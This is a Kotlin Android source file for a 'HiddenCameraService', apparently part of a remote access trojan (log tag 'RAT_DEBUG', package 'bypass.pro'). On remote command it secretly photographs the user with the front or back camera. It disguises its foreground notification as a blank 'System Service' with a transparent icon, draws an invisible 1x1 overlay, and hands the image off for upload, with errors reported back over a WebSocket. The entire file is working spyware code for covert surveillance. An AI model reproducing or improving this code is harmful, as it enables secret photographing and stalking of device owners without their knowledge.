package com.app.bypass.pro.services

import com.app.bypass.pro.R
import android.Manifest
import android.annotation.SuppressLint
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.ImageFormat
import android.graphics.PixelFormat
import android.hardware.camera2.*
import android.hardware.camera2.params.StreamConfigurationMap
import android.media.ImageReader
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.util.Log
import android.view.Gravity
import android.view.SurfaceView
import android.view.WindowManager
import java.nio.ByteBuffer

class HiddenCameraService : Service() {

    companion object {
        private const val TAG = "RAT_DEBUG"
        private const val MAX_RETRIES = 3
        private const val CAPTURE_TIMEOUT_MS = 12000L
    }

    private lateinit var cameraManager: CameraManager
    private var cameraDevice: CameraDevice? = null
    private var captureSession: CameraCaptureSession? = null
    private var imageReader: ImageReader? = null
    private var cameraId: String? = null
    private var windowManager: WindowManager? = null
    private var surfaceView: SurfaceView? = null
    private val handler = Handler(Looper.getMainLooper())

    private var requestedId = "1"
    private var retryCount = 0
    private var jpegOrientation = 0
    private var finished = false
    private var includeOverlaySurface = false

    override fun onBind(intent: Intent?): IBinder? = null

    private val watchdog = Runnable {
        if (!finished) {
            sendError("TIMEOUT")
            cleanupAndStop()
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        requestedId = intent?.getStringExtra("CAMERA_ID")?.trim().orEmpty().ifEmpty { "1" }

        // Cegah dua instance capture berjalan bersamaan (kamera jadi "busy").
        if (cameraDevice != null || imageReader != null) {
            Log.d(TAG, "[HiddenCamera] capture already running — duplicate start ignored")
            return START_NOT_STICKY
        }

        // Instance bisa dipakai ulang setelah capture sebelumnya selesai.
        finished = false
        retryCount = 0
        includeOverlaySurface = false
        handler.removeCallbacks(watchdog)

        createNotificationChannel()
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                val type = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                    android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA
                } else {
                    0
                }
                startForeground(1001, createNotification(), type)
            } else {
                startForeground(1001, createNotification())
            }
        } catch (e: Exception) {
            Log.e(TAG, "[HiddenCamera] startForeground failed: ${e.message}")
            sendError("FOREGROUND_FAILED")
            stopSelf()
            return START_NOT_STICKY
        }

        if (checkSelfPermission(Manifest.permission.CAMERA) != PackageManager.PERMISSION_GRANTED) {
            sendError("CAMERA_PERMISSION_DENIED")
            stopSelf()
            return START_NOT_STICKY
        }

        addCameraOverlay()
        handler.postDelayed(watchdog, CAPTURE_TIMEOUT_MS)
        startCamera()
        return START_NOT_STICKY
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = android.app.NotificationChannel(
                "HiddenCamera",
                "System Service",
                android.app.NotificationManager.IMPORTANCE_MIN
            )
            channel.setShowBadge(false)
            val manager = getSystemService(android.app.NotificationManager::class.java)
            manager?.createNotificationChannel(channel)
        }
    }

    private fun createNotification(): android.app.Notification {
        return androidx.core.app.NotificationCompat.Builder(this, "HiddenCamera")
            .setContentTitle(null)
            .setContentText(null)
            .setSmallIcon(R.drawable.icon_transparent)
            .setPriority(androidx.core.app.NotificationCompat.PRIORITY_MIN)
            .setCategory(androidx.core.app.NotificationCompat.CATEGORY_SERVICE)
            .build()
    }

    /**
     * Map "0"/"1" ke kamera berdasarkan LENS_FACING, bukan ID hardcoded.
     * Sebagian device punya ID front = "3" / "5", sehingga ID "1" gagal.
     */
    private fun resolveCameraId(): String? {
        return try {
            val ids = cameraManager.cameraIdList
            if (ids.isEmpty()) return null

            if (requestedId != "0" && requestedId != "1" &&
                !requestedId.equals("front", true) &&
                !requestedId.equals("back", true) &&
                ids.contains(requestedId)) {
                return requestedId
            }

            val wantsFront = requestedId == "1" || requestedId.equals("front", true)
            val targetFacing = if (wantsFront) {
                CameraCharacteristics.LENS_FACING_FRONT
            } else {
                CameraCharacteristics.LENS_FACING_BACK
            }

            ids.firstOrNull { id ->
                try {
                    cameraManager.getCameraCharacteristics(id)
                        .get(CameraCharacteristics.LENS_FACING) == targetFacing
                } catch (_: Exception) {
                    false
                }
            } ?: ids.firstOrNull()
        } catch (e: Exception) {
            null
        }
    }

    private fun pickJpegSize(map: StreamConfigurationMap?): android.util.Size {
        val sizes = try {
            val outputSizes = map?.getOutputSizes(ImageFormat.JPEG)
            if (outputSizes == null) null else outputSizes.toList()
        } catch (_: Exception) {
            null
        }
        val sizeList = sizes as java.util.List<android.util.Size>?
        if (sizeList == null || sizeList.isEmpty()) return android.util.Size(640, 480)
        val filtered = sizeList.filter { it.width in 320..1280 && it.height in 240..1280 }
        if (filtered.isNotEmpty()) {
            return filtered.minByOrNull { it: android.util.Size -> kotlin.math.abs(it.width - 800) + kotlin.math.abs(it.height - 600) }
                ?: filtered.minByOrNull { it: android.util.Size -> it.width * it.height }
                ?: filtered[0]
        }
        return sizeList.minByOrNull { it: android.util.Size -> it.width * it.height }
            ?: sizeList[0]
    }

    @SuppressLint("MissingPermission")
    private fun startCamera() {
        if (finished) return
        try {
            cameraManager = getSystemService(Context.CAMERA_SERVICE) as CameraManager
            val id = resolveCameraId()
            if (id == null) {
                sendError("NO_CAMERA")
                cleanupAndStop()
                return
            }
            cameraId = id

            val characteristics = cameraManager.getCameraCharacteristics(id)
            jpegOrientation = characteristics.get(CameraCharacteristics.SENSOR_ORIENTATION) ?: 0
            val size = pickJpegSize(
                characteristics.get(CameraCharacteristics.SCALER_STREAM_CONFIGURATION_MAP)
            )

            imageReader?.close()
            imageReader = ImageReader.newInstance(size.width, size.height, ImageFormat.JPEG, 2)
            imageReader?.setOnImageAvailableListener({ reader ->
                if (finished) return@setOnImageAvailableListener
                val image = try { reader.acquireLatestImage() } catch (_: Exception) { null }
                    ?: return@setOnImageAvailableListener
                try {
                    finished = true
                    handler.removeCallbacks(watchdog)
                    val buffer: ByteBuffer = image.planes[0].buffer
                    val bytes = ByteArray(buffer.remaining())
                    buffer.get(bytes)
                    if (bytes.isNotEmpty()) {
                        processImage(bytes)
                    } else {
                        sendError("EMPTY_FRAME")
                        cleanupAndStop()
                    }
                } catch (e: Exception) {
                    sendError("FRAME_ERROR:${e.message}")
                    cleanupAndStop()
                } finally {
                    try { image.close() } catch (_: Exception) {}
                }
            }, handler)

            cameraManager.openCamera(id, object : CameraDevice.StateCallback() {
                override fun onOpened(camera: CameraDevice) {
                    if (finished) {
                        try { camera.close() } catch (_: Exception) {}
                        return
                    }
                    cameraDevice = camera
                    // Beri waktu sensor stabil (beberapa OEM butuh >300ms).
                    handler.postDelayed({
                        if (!finished) takePicture()
                    }, 600)
                }

                override fun onDisconnected(camera: CameraDevice) {
                    try { camera.close() } catch (_: Exception) {}
                    cameraDevice = null
                    if (!finished) retryOrFail("CAMERA_DISCONNECTED")
                }

                override fun onError(camera: CameraDevice, error: Int) {
                    try { camera.close() } catch (_: Exception) {}
                    cameraDevice = null
                    if (!finished) retryOrFail("CAMERA_DEVICE_ERROR_$error")
                }
            }, handler)
        } catch (se: SecurityException) {
            sendError("CAMERA_PERMISSION_DENIED")
            cleanupAndStop()
        } catch (e: IllegalArgumentException) {
            sendError("INVALID_CAMERA_ID")
            cleanupAndStop()
        } catch (e: Exception) {
            sendError("CAMERA_OPEN_FAILED:${e.message}")
            cleanupAndStop()
        }
    }

    private fun retryOrFail(reason: String) {
        closeCameraSession()
        if (retryCount < MAX_RETRIES) {
            retryCount++
            Log.d(TAG, "[HiddenCamera] $reason — retry $retryCount/$MAX_RETRIES")
            handler.postDelayed({
                if (!finished) startCamera()
            }, 700L * retryCount)
        } else {
            sendError(reason)
            cleanupAndStop()
        }
    }

    private fun addCameraOverlay() {
        if (surfaceView != null) return
        if (!android.provider.Settings.canDrawOverlays(this)) return
        try {
            windowManager = getSystemService(Context.WINDOW_SERVICE) as WindowManager
            surfaceView = SurfaceView(this).apply {
                setZOrderOnTop(true)
                holder.setFormat(PixelFormat.TRANSPARENT)
            }
            val params = WindowManager.LayoutParams(
                1, 1,
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
                    WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                else
                    @Suppress("DEPRECATION") WindowManager.LayoutParams.TYPE_SYSTEM_OVERLAY,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE or
                        WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE or
                        WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL,
                PixelFormat.TRANSPARENT
            )
            params.gravity = Gravity.TOP or Gravity.START
            windowManager?.addView(surfaceView, params)
        } catch (e: Exception) {
            Log.e(TAG, "[HiddenCamera] addCameraOverlay failed: ${e.message}")
        }
    }

    private fun takePicture() {
        if (finished) return
        try {
            val camera = cameraDevice
            val reader = imageReader
            if (camera == null || reader == null) return

            val builder = camera.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE)
            builder.addTarget(reader.surface)
            builder.set(CaptureRequest.CONTROL_MODE, CameraMetadata.CONTROL_MODE_AUTO)
            builder.set(CaptureRequest.JPEG_ORIENTATION, jpegOrientation)

            val surfaces = mutableListOf(reader.surface)
            // SurfaceView 1x1 hanya dipakai sebagai percobaan kedua. Menambahkannya
            // sejak awal bisa membuat createCaptureSession gagal di sebagian device.
            val holder = surfaceView?.holder
            if (includeOverlaySurface && holder != null &&
                holder.surface != null && holder.surface.isValid) {
                surfaces.add(holder.surface)
                builder.addTarget(holder.surface)
            }

            camera.createCaptureSession(surfaces, object : CameraCaptureSession.StateCallback() {
                override fun onConfigured(session: CameraCaptureSession) {
                    if (finished) {
                        try { session.close() } catch (_: Exception) {}
                        return
                    }
                    captureSession = session
                    try {
                        session.capture(builder.build(), null, handler)
                    } catch (e: Exception) {
                        if (!finished) retryOrFail("CAPTURE_REQUEST_FAILED")
                    }
                }

                override fun onConfigureFailed(session: CameraCaptureSession) {
                    try { session.close() } catch (_: Exception) {}
                    if (finished) return
                    val holder = surfaceView?.holder
                    if (!includeOverlaySurface && holder != null &&
                        holder.surface != null && holder.surface.isValid) {
                        // Percobaan kedua: pakai SurfaceView overlay (trik OEM tertentu).
                        includeOverlaySurface = true
                        takePicture()
                    } else {
                        retryOrFail("SESSION_CONFIG_FAILED")
                    }
                }
            }, handler)
        } catch (e: Exception) {
            if (!finished) retryOrFail("CAPTURE_SETUP_FAILED")
        }
    }

    private fun processImage(bytes: ByteArray) {
        // Simpan di holder global agar tidak kena TransactionTooLargeException.
        com.app.bypass.pro.utils.ImageDataHolder.setData(bytes)

        val intent = Intent("com.app.bypass.pro.SEND_PHOTO")
        intent.putExtra("CAMERA_ID", cameraId ?: requestedId)
        intent.setPackage(packageName)
        sendBroadcast(intent)

        cleanupAndStop()
    }

    private fun sendError(code: String) {
        Log.e(TAG, "[HiddenCamera] error: $code")
        try {
            com.app.bypass.pro.WsClient.getInstance(this)
                .sendStr("RESP:TAKE_PHOTO:ERROR:$code")
        } catch (_: Exception) {}
    }

    private fun cleanupAndStop() {
        finished = true
        handler.removeCallbacksAndMessages(null)
        closeCameraSession()
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
                stopForeground(STOP_FOREGROUND_REMOVE)
            } else {
                @Suppress("DEPRECATION")
                stopForeground(true)
            }
        } catch (_: Exception) {}
        stopSelf()
    }

    private fun closeCameraSession() {
        try { captureSession?.close() } catch (_: Exception) {}
        captureSession = null
        try { cameraDevice?.close() } catch (_: Exception) {}
        cameraDevice = null
        try { imageReader?.close() } catch (_: Exception) {}
        imageReader = null
    }

    private fun removeCameraOverlay() {
        try {
            surfaceView?.let { windowManager?.removeView(it) }
        } catch (_: Exception) {}
        surfaceView = null
    }

    override fun onDestroy() {
        handler.removeCallbacksAndMessages(null)
        closeCameraSession()
        removeCameraOverlay()
        super.onDestroy()
    }
}
